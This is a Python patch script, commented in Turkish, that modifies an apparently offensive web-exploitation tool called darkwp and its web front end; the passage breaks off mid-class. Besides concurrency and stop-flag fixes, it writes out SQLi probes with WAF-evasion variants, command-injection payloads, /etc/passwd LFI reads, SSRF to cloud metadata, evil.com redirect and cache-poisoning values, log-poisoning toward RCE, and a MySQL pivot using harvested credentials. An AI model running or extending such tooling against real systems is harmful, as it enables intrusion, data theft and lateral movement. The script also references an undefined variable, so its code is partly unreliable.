import os, re
def rd(p):
    try: return open(p,encoding="utf-8").read()
    except Exception: print("DOSYA YOK:",p); return None
def wr(p,s): open(p,"w",encoding="utf-8").write(s)
def rep(s,old,new,label=""):
    if old in s: return s.replace(old,new,1), True
    print("  [YOK]", label); return s, False
def slc(s,start,end,new,label=""):
    i=s.find(start)
    if i<0: print("  [YOK start]",label); return s
    j=s.find(end,i)
    if j<0: print("  [YOK end]",label); return s
    return s[:i]+new+s[j:]

# ============ darkwp.py ============
p="darkwp.py"; s=rd(p)
if s:
    # K-2 Resp.json()
    s,_=rep(s, r'''class Resp:
    def __init__(self,status,text,headers,url,cookies=None):
        self.status_code=status; self.text=text; self.headers=headers; self.url=url; self.cookies=cookies or []''',
    r'''class Resp:
    def __init__(self,status,text,headers,url,cookies=None):
        self.status_code=status; self.text=text; self.headers=headers; self.url=url; self.cookies=cookies or []
    def json(self):
        return json.loads(self.text)''', "K2 Resp.json")

    # I-3 Oracle baseline None filtre
    s,_=rep(s, r'''    def baseline_time(self,point,param):
        key=(point["url"],point["method"],param)
        if key in self.cache: return self.cache[key]
        with _NoJitter(self.http.bus):
            ts=[]
            for _ in range(3):
                t0=time.time(); inject(self.http,point,param,point["data"][param]); ts.append(time.time()-t0)
        ts.sort(); med=max(ts[len(ts)//2],0.05); self.cache[key]=med; return med''',
    r'''    def baseline_time(self,point,param):
        key=(point["url"],point["method"],param)
        if key in self.cache: return self.cache[key]
        with _NoJitter(self.http.bus):
            ts=[]
            for _ in range(3):
                t0=time.time()
                _r=inject(self.http,point,param,point["data"][param])
                if _r is not None: ts.append(time.time()-t0)
        if not ts: self.cache[key]=0.8; return 0.8
        ts.sort(); med=max(ts[len(ts)//2],0.05); self.cache[key]=med; return med''', "I3 Oracle")

    # I-1 Bus.log kilit
    s,_=rep(s, r'''    def log(self,msg):
        print(msg)
        try:
            with open(self.logpath,"a",encoding="utf-8") as f: f.write(ANSI.sub("",msg)+"\n")
        except Exception: pass''',
    r'''    def log(self,msg):
        print(msg)
        try:
            with self._lock:
                with open(self.logpath,"a",encoding="utf-8") as f: f.write(ANSI.sub("",msg)+"\n")
        except Exception: pass''', "I1 Bus.log lock")

    # O2 log_error kilit
    s,_=rep(s, r'''    def log_error(self,who,e):
        key=(who,str(e)); self.errors.append(key)
        if getattr(self,"_last_err",None)==key:
            self._err_repeat=getattr(self,"_err_repeat",0)+1; return
        if getattr(self,"_err_repeat",0)>0:
            self.log(f"  {C.Y}[HATA:{who}]{C.W} onceki hata {self._err_repeat} kez daha tekrarlandi")
        self._last_err=key; self._err_repeat=0
        self.log(f"  {C.Y}[HATA:{who}]{C.W} {e}")''',
    r'''    def log_error(self,who,e):
        key=(who,str(e))
        with self._lock:
            self.errors.append(key)
            if getattr(self,"_last_err",None)==key:
                self._err_repeat=getattr(self,"_err_repeat",0)+1; return
            prev=getattr(self,"_err_repeat",0)
            self._last_err=key; self._err_repeat=0
        if prev>0:
            self.log(f"  {C.Y}[HATA:{who}]{C.W} onceki hata {prev} kez daha tekrarlandi")
        self.log(f"  {C.Y}[HATA:{who}]{C.W} {e}")''', "O2 log_error lock")

    # O4 OOB.got kilit
    s,_=rep(s, r'''    def got(self,tok):
        if self.hits.get(tok): return True
        with self._lock:
            return any(tok in line for line in self._lines)''',
    r'''    def got(self,tok):
        with self._lock:
            if self.hits.get(tok): return True
            return any(tok in line for line in self._lines)''', "O4 OOB.got")

    # I6 OOB interactsh cleanup
    s,_=rep(s, r'''            deadline=time.time()+6
            while time.time()<deadline and not self._domain: time.sleep(0.2)
            if self._domain: self.base="http://"+self._domain
        except Exception: self.proc=None''',
    r'''            deadline=time.time()+6
            while time.time()<deadline and not self._domain: time.sleep(0.2)
            if self._domain: self.base="http://"+self._domain
            else:
                try: self.proc.terminate()
                except Exception: pass
                self.proc=None
        except Exception:
            if getattr(self,"proc",None):
                try: self.proc.terminate()
                except Exception: pass
            self.proc=None''', "I6 interactsh")

    # O3 _fail lock
    s,_=rep(s, r'''                except Exception as e:
                    with self.bus._req_lock:
                        self._fail+=1; trig=self._fail>=3
                    if trig: self.use_urllib=True
                    self.bus.log_error("requests",e)
                    return self._urllib(url,method,params,data,hdrs,allow_redirects,timeout)''',
    r'''                except Exception as e:
                    with self.bus._req_lock:
                        self._fail+=1
                        if self._fail>=3: self.use_urllib=True
                    self.bus.log_error("requests",e)
                    return self._urllib(url,method,params,data,hdrs,allow_redirects,timeout)''', "O3 _fail")

    # qtable/stats resume
    s,_=rep(s, r'''        for k in ("secrets","creds","authenticated","lfi_hits","oob_pending","shots","soft404_len","open_ports","tech","waf"):''',
    r'''        for k in ("secrets","creds","authenticated","lfi_hits","oob_pending","shots","soft404_len","open_ports","tech","waf","qtable","stats"):''', "qtable load")
    s,_=rep(s, r'''"tech":bus.data["tech"],"waf":bus.data["waf"],"soft404_len":bus.data["soft404_len"]}}''',
    r'''"tech":bus.data["tech"],"waf":bus.data["waf"],"soft404_len":bus.data["soft404_len"],"qtable":bus.data.get("qtable",{}),"stats":bus.data.get("stats",{})}}''', "qtable state")

    # K1 _to_jsonable + save_state
    if "_to_jsonable" not in s:
        s,_=rep(s, "class DB:\n", r'''def _to_jsonable(o):
    if isinstance(o,set): return list(o)
    if isinstance(o,dict): return {str(k): _to_jsonable(v) for k,v in o.items()}
    if isinstance(o,(list,tuple)): return [_to_jsonable(x) for x in o]
    return o

class DB:
''', "K1 _to_jsonable")
    s,_=rep(s, r'''    def save_state(self,target,obj):
        with self.lock:
            self.conn.execute("INSERT INTO state(target,data) VALUES(?,?) ON CONFLICT(target) DO UPDATE SET data=excluded.data",(target,json.dumps(obj,default=str)))
            self.conn.commit()''',
    r'''    def save_state(self,target,obj):
        obj=_to_jsonable(obj)
        with self.lock:
            self.conn.execute("INSERT INTO state(target,data) VALUES(?,?) ON CONFLICT(target) DO UPDATE SET data=excluded.data",(target,json.dumps(obj,default=str)))
            self.conn.commit()''', "K1 save_state")

    # Bus.stopping + tum dongulere
    if "def stopping(self)" not in s:
        s,_=rep(s, '''    def add_finding(self,name,sev,url="",detail="",evidence="",exploited=False,how="",category="",confidence=""):\n''',
        '''    def stopping(self):
        if STOP_EVENT.is_set(): return True
        if self.deadline and time.time() > self.deadline: return True
        return False
    def add_finding(self,name,sev,url="",detail="",evidence="",exploited=False,how="",category="",confidence=""):\n''', "Bus.stopping")

    for old,new,lab in [
      ('''        for point in bus.points[:bus.max_points]:
            for param in list(point["data"].keys()):
                r,used=inject_waf(http,point,param,"'",bus)''',
       '''        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                r,used=inject_waf(http,point,param,"'",bus)''', "SQLi"),
      ('''        for point in bus.points[:bus.max_points]:
            for param in list(point["data"].keys()):
                if not any(h in param.lower() for h in self.HINTS): continue
                for pl in [";id;#","|id"]:''',
       '''        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                if not any(h in param.lower() for h in self.HINTS): continue
                for pl in [";id;#","|id"]:''', "CMdi"),
      ('''        for point in bus.points[:bus.max_points]:
            for param in list(point["data"].keys()):
                if not any(h in param.lower() for h in self.HINTS): continue
                r=inject(http,point,param,"../../../../etc/passwd")''',
       '''        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                if not any(h in param.lower() for h in self.HINTS): continue
                r=inject(http,point,param,"../../../../etc/passwd")''', "LFI"),
      ('''        for point in bus.points[:bus.max_points]:
            for param in list(point["data"].keys()):
                if not any(h in param.lower() for h in self.HINTS): continue
                matched=False''',
       '''        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                if not any(h in param.lower() for h in self.HINTS): continue
                matched=False''', "SSRF"),
      ('''        for point in bus.points[:bus.max_points]:
            for param in list(point["data"].keys()):
                if not any(h in param.lower() for h in self.HINTS): continue
                data=dict(point["data"]); data[param]="https://evil.com"''',
       '''        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                if not any(h in param.lower() for h in self.HINTS): continue
                data=dict(point["data"]); data[param]="https://evil.com"''', "Redirect"),
      ('''        for point in bus.points[:bus.max_points]:
            for param in list(point["data"].keys()):
                for pl in self.PAYLOADS:''',
       '''        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                for pl in self.PAYLOADS:''', "XSS"),
      ('''        for point in bus.points[:bus.max_points]:
            for param in list(point["data"].keys()):
                for pl in self.PAY:''',
       '''        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                for pl in self.PAY:''', "SSTI"),
      ('''        for point in bus.points[:bus.max_points]:
            for param in list(point["data"].keys()):
                for pl in ["'","\\"","{\\"$ne\\":null}"]:''',
       '''        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param in list(point["data"].keys()):
                if bus.stopping(): break
                for pl in ["'","\\"","{\\"$ne\\":null}"]:''', "NoSQL"),
      ('''        for point in bus.points[:bus.max_points]:
            for param,val in list(point["data"].items()):''',
       '''        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            for param,val in list(point["data"].items()):
                if bus.stopping(): break''', "IDOR"),
      ('''        for point in bus.points[:bus.max_points]:
            if point["method"].upper()!="GET": continue
            for param in list(point["data"].keys()):''',
       '''        for point in bus.points[:bus.max_points]:
            if bus.stopping(): break
            if point["method"].upper()!="GET": continue
            for param in list(point["data"].keys()):
                if bus.stopping(): break''', "CRLF"),
    ]:
        s,_=rep(s,old,new,lab)

    # K3 exploiter yok uyarisi
    s,_=rep(s, r'''            done=False
            for agent in self.exploiters.get(c["type"],[]):
                try:''',
    r'''            done=False
            _agents=self.exploiters.get(c["type"],[])
            if not _agents:
                self.bus.log(f"  {C.Y}[!]{C.W} {c['type']} icin exploiter yok -> atlandi")
                continue
            for agent in _agents:
                try:''', "K3 exploiter yok")

    # I8 XSS false positive
    s,_=rep(s, r'''if r and (pl in r.text or '"><svg/onload=alert(1)>' in r.text or "darkwpXSS'><script>" in r.text):''',
           r'''if r and pl in r.text:''', "I8 XSS FP")

    # I5 subs http uzerinden
    s,_=rep(s, r'self.tech(bus,r); self.waf(bus,r); self.ports(bus); self.subs(bus);',
           r'self.tech(bus,r); self.waf(bus,r); self.ports(bus); self.subs(bus,http);', "subs call")
    s,_=rep(s, r'''    def subs(self,bus):
        subs=set()
        try:
            r=requests.get(f"https://crt.sh/?q=%25.{bus.domain}&output=json",timeout=20,verify=False)
            if r.status_code==200:
                for e in r.json():''',
    r'''    def subs(self,bus,http=None):
        subs=set()
        try:
            if http is not None:
                r=http.request(f"https://crt.sh/?q=%25.{bus.domain}&output=json",timeout=20)
                data=r.json() if (r and hasattr(r,"json")) else (json.loads(r.text) if r else [])
                status=r.status_code if r else 0
            else:
                r=requests.get(f"https://crt.sh/?q=%25.{bus.domain}&output=json",timeout=20,verify=False)
                data=r.json(); status=r.status_code
            if status==200:
                for e in data:''', "subs body")

    # I7 FileAgent chunked
    i=s.find("        bus.log(C.BOLD+\"\\n[A22] FileAgent\"+C.W)")
    if i>=0:
        j=s.find("\n    def exploit(self,cand,bus,http):", i)
        if j>i:
            new=r'''        bus.log(C.BOLD+"\n[A22] FileAgent"+C.W)
        rnd=http.request(urljoin(bus.target+"/","darkwp_nonexistent_9f3k"),allow_redirects=False)
        rl=len(rnd.text) if rnd else 0
        bus.data["soft404_len"]=rl
        wl=load_wordlist()
        def chk(p):
            if STOP_EVENT.is_set(): return None
            if bus.deadline and time.time()>bus.deadline: return None
            url=urljoin(bus.target+"/",p.lstrip("/")); r=http.request(url,allow_redirects=False)
            if r and r.status_code==200 and not (rl>0 and abs(len(r.text)-rl)<25):
                return (p,url)
            return None
        CHUNK=max(bus.threads*4,20)
        with ThreadPoolExecutor(max_workers=bus.threads) as ex:
            for i0 in range(0,len(wl),CHUNK):
                if STOP_EVENT.is_set(): break
                if bus.deadline and time.time()>bus.deadline: break
                batch=wl[i0:i0+CHUNK]
                for fu in as_completed([ex.submit(chk,p) for p in batch]):
                    res=fu.result()
                    if res: bus.add_candidate({"type":"file","url":res[1],"path":res[0],"score":8 if res[0] in HIGH_FILES else 5})
'''
            # replace from bus.log line up to but not incl exploit; keep preceding def discover line intact?
            # i points at bus.log; previous line is "    def discover(self,bus,http):" and before blank line.
            # We insert 8-space content; but need replace from i to j with new then j starts "\n    def exploit"
            k=s.rfind("    def discover(self,bus,http):", 0, i)
            if k>=0 and (i-k) < 60:
                s = s[:i]+new.strip("\n").lstrip("\n")  # hmm ensure indentation
            # simpler: replace slice from i to j
            s = s[:i] + new.rstrip("\n") + s[j:]
    # JWTAgent/Cache/Mass return fixes
    s,_=rep(s, r'''            bus.add_finding("JWT bulundu (analiz)","Low",cand["url"],"alg="+alg_hdr+" token="+cand["token"][:24],ev,exploited=False,how="decode",category="JWT")
        return True''',
    r'''            bus.add_finding("JWT bulundu (analiz)","Low",cand["url"],"alg="+alg_hdr+" token="+cand["token"][:24],ev,exploited=False,how="decode",category="JWT")
        return bool(sec)''', "JWT return")
    s,_=rep(s, r'''                        exploited=cached,confidence=("kesin" if cached else "olası"),how="X-Forwarded-Host: evil.com",category="Cache")
        return True''',
    r'''                        exploited=cached,confidence=("kesin" if cached else "olası"),how="X-Forwarded-Host: evil.com",category="Cache")
        return cached''', "CachePoison return")
    s,_=rep(s, r'''            bus.add_finding("Mass Assignment (olasi)","Medium",cand["url"],"admin/role alanlari enjekte edildi","yanit degisti",
                            exploited=False,confidence="olası",how="POST + "+str(cand["extra"]),category="API"); return True''',
    r'''            bus.add_finding("Mass Assignment (olasi)","Medium",cand["url"],"admin/role alanlari enjekte edildi","yanit degisti",
                            exploited=False,confidence="olası",how="POST + "+str(cand["extra"]),category="API"); return False''', "MassAssign return")

    # I4 ChainAgent MySQL finally (class slice)
    s=slc(s, "class ChainAgent(Agent):", "class Supervisor:", r'''class ChainAgent(Agent):
    name="ChainAgent"
    def followup(self,bus,http):
        if not bus.data.get("open_ports"):
            bus.log("  [i] ChainAgent: acik port bilgisi yok (redis/es/mysql pivot atlandi)")
        try:
            if 6379 in bus.data.get("open_ports",[]):
                s=socket.socket(); s.settimeout(3); s.connect((bus.domain,6379)); s.sendall(b"PING\r\n"); d=s.recv(64); s.close()
                if b"PONG" in d:
                    bus.add_finding("Redis kimlik dogrulamasiz (unauth)","Critical",bus.domain,"6379 PING->PONG","RCE/veri erisimi",
                                    exploited=True,confidence="kesin",how="redis PING",category="PostExploit")
        except Exception: pass
        try:
            if 9200 in bus.data.get("open_ports",[]):
                r=http.request(f"http://{bus.domain}:9200/_cat/indices")
                if r and r.status_code==200 and len(r.text.strip())>0:
                    bus.add_finding("Elasticsearch acik (unauth)","High",bus.domain,"indeksler okunabilir",r.text[:120],
                                    exploited=True,confidence="kesin",how="GET _cat/indices",category="PostExploit")
        except Exception: pass
        try:
            dbc=None
            for c in bus.data.get("creds",[]):
                raw=c.get("raw",{})
                u=next((raw[k] for k in raw if k.upper() in ("DB_USER","MYSQL_USER","DB_USERNAME")),None)
                p=next((raw[k] for k in raw if k.upper() in ("DB_PASS","DB_PASSWORD","MYSQL_PASSWORD","PASS")),None)
                if u and p: dbc=(u,p); break
            if dbc and 3306 in bus.data.get("open_ports",[]):
                if ensure_pkg("pymysql",timeout=45):
                    import pymysql
                    conn=None
                    try:
                        conn=pymysql.connect(host=bus.domain,user=dbc[0],password=dbc[1],connect_timeout=5)
                        cur=conn.cursor(); cur.execute("SELECT VERSION()"); ver=cur.fetchone()
                        bus.add_finding("PIVOT: MySQL'e gercek baglanti","Critical",bus.domain,f"{dbc[0]}:{dbc[1]}","VERSION="+str(ver),
                                        exploited=True,confidence="kesin",how="pymysql baglanti",category="Pivot")
                    finally:
                        if conn is not None:
                            try: conn.close()
                            except Exception: pass
                else:
                    bus.log("  [!] pymysql kurulamadi -> MySQL pivot atlandi")
        except Exception as e: bus.log_error("mysql_pivot",e)
        try:
            hits=bus.data.get("lfi_hits",[])
            if hits:
                http.request(bus.target,headers={"User-Agent":"darkwpLOGPROOF"})
                for h in hits[:2]:
                    for logp in ("/var/log/nginx/access.log","/var/log/apache2/access.log","/var/log/httpd/access_log"):
                        r=inject(http,h["point"],h["param"],"../../../../.."+logp)
                        if r and "darkwpLOGPROOF" in r.text:
                            bus.add_finding("Log Poisoning (LFI->RCE yolu)","High",h["point"]["url"],h["param"],
                                            "User-Agent loga yaziliyor, LFI ile okunabiliyor",exploited=True,confidence="olası",
                                            how="User-Agent + LFI",category="LFI"); return
        except Exception: pass

''', "I4 ChainAgent")

    # BrowserEngine class with finally
    s=slc(s, "class BrowserEngine:", "class Bus:", r'''class BrowserEngine:
    def __init__(self,headless=True):
        self.kind=None; self._pw=None; self._browser=None; self.driver=None
        try:
            from playwright.sync_api import sync_playwright
            self._pw=sync_playwright().start()
            try:
                self._browser=self._pw.chromium.launch(headless=headless,args=["--no-sandbox"]); self.kind="playwright"; return
            except Exception:
                try: self._pw.stop()
                except Exception: pass
                self._pw=None
        except Exception: pass
        try:
            from selenium import webdriver
            from selenium.webdriver.chrome.options import Options
            o=Options()
            for a in ("--headless=new","--no-sandbox","--disable-gpu","--disable-dev-shm-usage"): o.add_argument(a)
            self.driver=webdriver.Chrome(options=o); self.kind="selenium"; return
        except Exception: pass
        try:
            from selenium import webdriver
            from selenium.webdriver.firefox.options import Options
            o=Options(); o.add_argument("--headless"); self.driver=webdriver.Firefox(options=o); self.kind="selenium-ff"; return
        except Exception: pass
    def _pw_page(self,url,wait=1.5):
        page=self._browser.new_page()
        try: page.goto(url,timeout=15000,wait_until="domcontentloaded")
        except Exception: pass
        try: page.wait_for_timeout(int(wait*1000))
        except Exception: pass
        return page
    def check_marker(self,url):
        if not self.kind: return None
        if self.kind=="playwright":
            page=None
            try:
                page=self._pw_page(url)
                try: v=page.evaluate("window.__dwp_xss||0")
                except Exception: v=0
                src=page.content()
                return "executed" if v else ("dom" if "window.__dwp_xss" in src else None)
            except Exception: return None
            finally:
                if page is not None:
                    try: page.close()
                    except Exception: pass
        try:
            self.driver.get(url); time.sleep(1.0)
            try: v=self.driver.execute_script("return window.__dwp_xss||0")
            except Exception: v=0
            return "executed" if v else ("dom" if "window.__dwp_xss" in self.driver.page_source else None)
        except Exception: return None
    def crawl_network(self,url):
        res={"requests":[],"storage":{}}
        if self.kind!="playwright" or not self._browser: return res
        page=None
        try:
            page=self._browser.new_page()
            page.on("request", lambda r: res["requests"].append(r.url))
            try: page.goto(url,timeout=15000,wait_until="networkidle")
            except Exception: pass
            try: res["storage"]=page.evaluate("()=>Object.assign({},window.localStorage)")
            except Exception: pass
        except Exception: pass
        finally:
            if page is not None:
                try: page.close()
                except Exception: pass
        return res
    def flow(self,url):
        res={"requests":[],"storage":{},"after_url":None}
        if self.kind!="playwright" or not self._browser: return res
        page=None
        try:
            page=self._browser.new_page()
            page.on("request", lambda r: res["requests"].append(r.url))
            try: page.goto(url,timeout=15000,wait_until="domcontentloaded")
            except Exception: pass
            page.wait_for_timeout(1000)
            try:
                for f in page.query_selector_all("form")[:3]:
                    for inp in f.query_selector_all("input,textarea"):
                        t=(inp.get_attribute("type") or "text").lower()
                        if t in ("text","email","search","url","tel"):
                            try: inp.fill("dwp"+uuid.uuid4().hex[:6])
                            except Exception: pass
                    btn=f.query_selector("button, input[type=submit]")
                    if btn:
                        try: btn.click(timeout=3000); page.wait_for_timeout(800)
                        except Exception: pass
            except Exception: pass
            try: res["storage"]=page.evaluate("()=>Object.assign({},window.localStorage)")
            except Exception: pass
            res["after_url"]=page.url
        except Exception: pass
        finally:
            if page is not None:
                try: page.close()
                except Exception: pass
        return res
    def check_proto(self,url):
        if self.kind!="playwright" or not self._browser: return False
        page=None
        try:
            page=self._browser.new_page()
            try: page.goto(url,timeout=15000,wait_until="domcontentloaded")
            except Exception: pass
            page.wait_for_timeout(1200)
            v=page.evaluate("()=>{try{return ({}).dp||window.__dp||null}catch(e){return null}}")
            return bool(v)
        except Exception: return False
        finally:
            if page is not None:
                try: page.close()
                except Exception: pass
    def screenshot(self,url,path):
        if not self.kind: return None
        if self.kind=="playwright":
            page=None
            try:
                page=self._pw_page(url); page.screenshot(path=path); return path
            except Exception: return None
            finally:
                if page is not None:
                    try: page.close()
                    except Exception: pass
        try:
            self.driver.get(url); time.sleep(1.0); self.driver.save_screenshot(path); return path
        except Exception: return None
    def close(self):
        try:
            if self.kind=="playwright" and self._browser: self._browser.close()
            if self._pw:
                try: self._pw.stop()
                except Exception: pass
            elif self.driver: self.driver.quit()
        except Exception: pass

''', "BrowserEngine class")

    # OOBFollowup class slice (I12)
    s=slc(s, "class OOBFollowupAgent(Agent):", "class ChainAgent(Agent):", r'''class OOBFollowupAgent(Agent):
    name="OOBFollowupAgent"
    def followup(self,bus,http):
        pend=bus.data.get("oob_pending",[])
        if not pend or not bus.oob: return
        bus.log(C.BOLD+"\n[A25] OOBFollowupAgent"+C.W)
        end=time.time()+8
        if bus.deadline: end=min(end, bus.deadline)
        while time.time()<end:
            if STOP_EVENT.is_set(): break
            if all(bus.oob.got(p["token"]) for p in pend): break
            for _ in range(4):
                if STOP_EVENT.is_set(): break
                time.sleep(0.5)
        for p in pend:
            if bus.oob.got(p["token"]):
                bus.add_finding(p.get("label",p["type"])+" (OOB)","High",p["url"],"callback alindi",p["token"],
                                exploited=True,confidence="kesin",how=p.get("how","OOB"),category="OOB")

''', "OOBFollowup class")

    # do_scan finally save_qtable
    s,_=rep(s, r'''        save_stats(bus,"darkwp_bandit.json")
        try: newc=report(bus,db)''',
    r'''        save_stats(bus,"darkwp_bandit.json")
        try: save_qtable(bus.data.get("qtable",{}),"darkwp_qtable.json")
        except Exception: pass
        try: newc=report(bus,db)''', "do_scan save_qtable")

    wr(p,s); print("darkwp.py PATCHED, degisti:", s!=orig)

# ============ webapp.py ============
p="webapp.py"; w=rd(p)
if w:
    # start route race
    w=slc(w, '@app.route("/start",methods=["POST"])', '@app.route("/stop"', r'''@app.route("/start",methods=["POST"])
def start():
    with LOCK:
        if STATE["running"]:
            return jsonify({"ok":False,"msg":"Tarama zaten calisiyor"})
        STATE["running"]=True
    try:
        d=request.get_json(force=True) or {}
        url=(d.get("url") or "").strip()
        if not url:
            with LOCK: STATE["running"]=False
            return jsonify({"ok":False,"msg":"URL bos"})
        skip=d.get("skip") or "browser,tool"
        if d.get("browser"):
            skip=",".join([t for t in skip.split(",") if t.strip() and t.strip().lower()!="browser"])
        hdr=(d.get("header") or "").strip()
        cfg={"url":url,"list":None,"header":[hdr] if hdr else None,
             "workers":1,"threads":int(d.get("threads") or 12),"timeout":int(d.get("timeout") or 10),
             "max_pages":int(d.get("max_pages") or 25),"depth":int(d.get("depth") or 2),
             "max_points":int(d.get("max_points") or 40),"max_requests":int(d.get("max_requests") or 2000),
             "jitter":float(d.get("jitter") or 0.1),"proxy":None,"webhook":None,"oob":None,"exclude":None,
             "skip":skip or None,"browser":bool(d.get("browser")),"watch":0,
             "resume":bool(d.get("resume")),"rediscover":False,"selftest":False,
             "interactsh":False,"epss":bool(d.get("epss")),
             "max_seconds":int(d.get("max_seconds") or 240),
             "autoinstall":False,"no_autoinstall":False}
        with LOCK: LOGS.clear()
        STATE.update({"done":False,"error":None,"target":url,"findings":[],
                      "summary":{},"reports":[],"errors":[],"started":time.time()})
        try: dw.STOP_EVENT.clear()
        except Exception: pass
        threading.Thread(target=run_scan,args=(cfg,),daemon=True).start()
    except Exception as e:
        with LOCK: STATE["running"]=False
        return jsonify({"ok":False,"msg":str(e)})
    return jsonify({"ok":True})

''', "webapp /start")

    # file whitelist
    w=slc(w, '@app.route("/file/<path:name>")', "\nHTML = r'''", r'''@app.route("/file/<path:name>")
def files(name):
    bn=os.path.basename(name)
    if not (bn.startswith("rapor_") or bn.startswith("shot_")):
        return jsonify({"error":"forbidden"}), 403
    if not os.path.isfile(os.path.join(BASE,bn)):
        return jsonify({"error":"not found"}), 404
    return send_from_directory(BASE,bn)
''', "webapp /file")

    # run_scan save_qtable
    w,_=rep(w, r'''        dw.do_scan(a,oob,db,cfg["url"],qt)
        oob.stop()''',
    r'''        dw.do_scan(a,oob,db,cfg["url"],qt)
        try: dw.save_qtable(qt, os.path.join(BASE,"darkwp_qtable.json"))
        except Exception: pass
        oob.stop()''', "webapp save_qtable")

    # innerHTML self-XSS
    w,_=rep(w, r'''  tr.innerHTML="<td class='"+f.severity+"'>"+f.severity+"</td><td>"+(f.name||"")+"</td><td style='font-size:11px'>"+(f.url||"")+"</td><td style='font-size:11px'>"+(f.how||"")+"</td>";''',
    r'''  var td=document.createElement("td"); td.className=f.severity||""; td.textContent=f.severity||""; tr.appendChild(td);
  td=document.createElement("td"); td.textContent=f.name||""; tr.appendChild(td);
  td=document.createElement("td"); td.style.fontSize="11px"; td.textContent=f.url||""; tr.appendChild(td);
  td=document.createElement("td"); td.style.fontSize="11px"; td.textContent=f.how||""; tr.appendChild(td);''', "webapp innerHTML")

    wr(p,w); print("webapp.py PATCHED")

# ============ tier1.py ============
p="agents/tier1.py"; a=rd(p)
if a:
    # K1 _hidden indentation
    bad='def _hidden(html):\nd = {}'
    if bad in a:
        a=a.replace(bad,'def _hidden(html):\n    d = {}',1); print("  K1 _hidden indent fixed")
    # K3 tamper guard
    if "_dwp_patched" not in a:
        a,_=rep(a, r'''try:
    _orig_tamper = dw.tamper_variants
    def _tamper2(payload):
        vs = list(_orig_tamper(payload))
        try:
            for word in ("SELECT","UNION","SLEEP","OR","AND","WAITFOR"):
                if word in payload:
                    vs.append(payload.replace(word, word[0] + "".join(c.lower() if i % 2 else c for i, c in enumerate(word[1:]))))
            if " " in payload:
                vs.append(payload.replace(" ", "%09"))
        except Exception: pass
        out = []
        for v in vs:
            if v not in out: out.append(v)
        return out
    dw.tamper_variants = _tamper2
except Exception: pass''',
        r'''if not getattr(dw.tamper_variants, "_dwp_patched", False):
    _orig_tamper = dw.tamper_variants
    def _tamper2(payload):
        vs = list(_orig_tamper(payload))
        try:
            for word in ("SELECT","UNION","SLEEP","OR","AND","WAITFOR"):
                if word in payload:
                    vs.append(payload.replace(word, word[0] + "".join(c.lower() if i % 2 else c for i, c in enumerate(word[1:]))))
            if " " in payload:
                vs.append(payload.replace(" ", "%09"))
        except Exception: pass
        out = []
        for v in vs:
            if v not in out: out.append(v)
        return out
    _tamper2._dwp_patched = True
    dw.tamper_variants = _tamper2''', "K3 tamper guard")
    # K4 ParamMiner class
    a=slc(a, "class ParamMinerAgent(Agent):", "class ApiDeepAgent(Agent):", r'''class ParamMinerAgent(Agent):
    name = "ParamMinerAgent"
    handles = ["paramdeep"]
    def discover(self, bus, http):
        eps = []; seen = set()
        for l in bus.links:
            sp = urlsplit(l)
            base = urlunsplit((sp.scheme, sp.netloc, sp.path, "", ""))
            if base in seen: continue
            seen.add(base)
            query = dict(dw.parse_qsl(sp.query, keep_blank_values=True))
            eps.append((base, query))
        cnt = 0
        names = list(dict.fromkeys((dw.PARAMS or []) + EXTRA_PARAMS))
        for ep, base_data in eps[:4]:
            if cnt >= 20: break
            base = http.request(ep, params=base_data) if base_data else http.request(ep)
            if not base: continue
            bl = len(base.text or ""); bs = base.status_code; btxt = base.text or ""
            for p in names[:50]:
                if cnt >= 20: break
                params = dict(base_data); params[p] = "1"
                r = http.request(ep, params=params)
                if not r: continue
                if r.status_code != bs or abs(len(r.text or "") - bl) > 25 or dw.ratio(btxt, r.text or "") < 0.98:
                    bus.add_point(ep, "GET", {p: "test"})
                    bus.add_candidate({"type":"paramdeep","url":ep,"method":"GET","data":base_data,"param":p,"score":7})
                    cnt += 1
    def exploit(self, cand, bus, http):
        point = {"url":cand["url"],"method":cand["method"],"data":cand.get("data") or {}}
        param = cand.get("param")
        if not param: return False
        r = dw.inject(http, point, param, "'")
        if r and dw.is_sql_error(r.text or ""):
            bus.add_finding("SQL Injection (param-mining)","High",cand["url"],"param=" + param,
                dw.clean(r.text or "")[:120],exploited=True,confidence="kesin",
                how=bus.curl(point,param,"'"),category="SQLi"); return True
        pl = 'dwpPM"><svg/onload=alert(1)>'
        r = dw.inject(http, point, param, pl)
        if r and pl in (r.text or ""):
            bus.add_finding("Reflected XSS (param-mining)","Medium",cand["url"],"param=" + param,
                "payload yansidi",exploited=True,confidence="kesin",
                how=bus.curl(point,param,pl),category="XSS"); return True
        r = dw.inject(http, point, param, "../../../../etc/passwd")
        if r and "root:x:0:0:" in (r.text or ""):
            bus.add_finding("LFI (param-mining)","High",cand["url"],"param=" + param,
                "passwd okundu",exploited=True,confidence="kesin",
                how=bus.curl(point,param,"../../../../etc/passwd"),category="LFI"); return True
        if any(h in param.lower() for h in ("url","uri","host","site","src","link","callback","domain")):
            tgt = "http://169.254.169.254/latest/meta-data/"
            r = dw.inject(http, point, param, tgt)
            if r and "ami-id" in (r.text or ""):
                bus.add_finding("SSRF (param-mining)","High",cand["url"],"param=" + param,
                    "metadata sizdi",exploited=True,confidence="kesin",
                    how=bus.curl(point,param,tgt),category="SSRF"); return True
        return False

''', "K4 ParamMiner")
    # K5 JWTDeep class (return False unless sec)
    a=slc(a, "class JWTDeepAgent(Agent):", "class ParamMinerAgent(Agent):", r'''class JWTDeepAgent(Agent):
    name = "JWTDeepAgent"
    handles = ["jwtd"]
    def discover(self, bus, http):
        toks = set()
        try:
            for u in [bus.target] + list(bus.links)[:6]:
                r = http.request(u)
                if not r: continue
                toks |= set(re.findall(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*", r.text or ""))
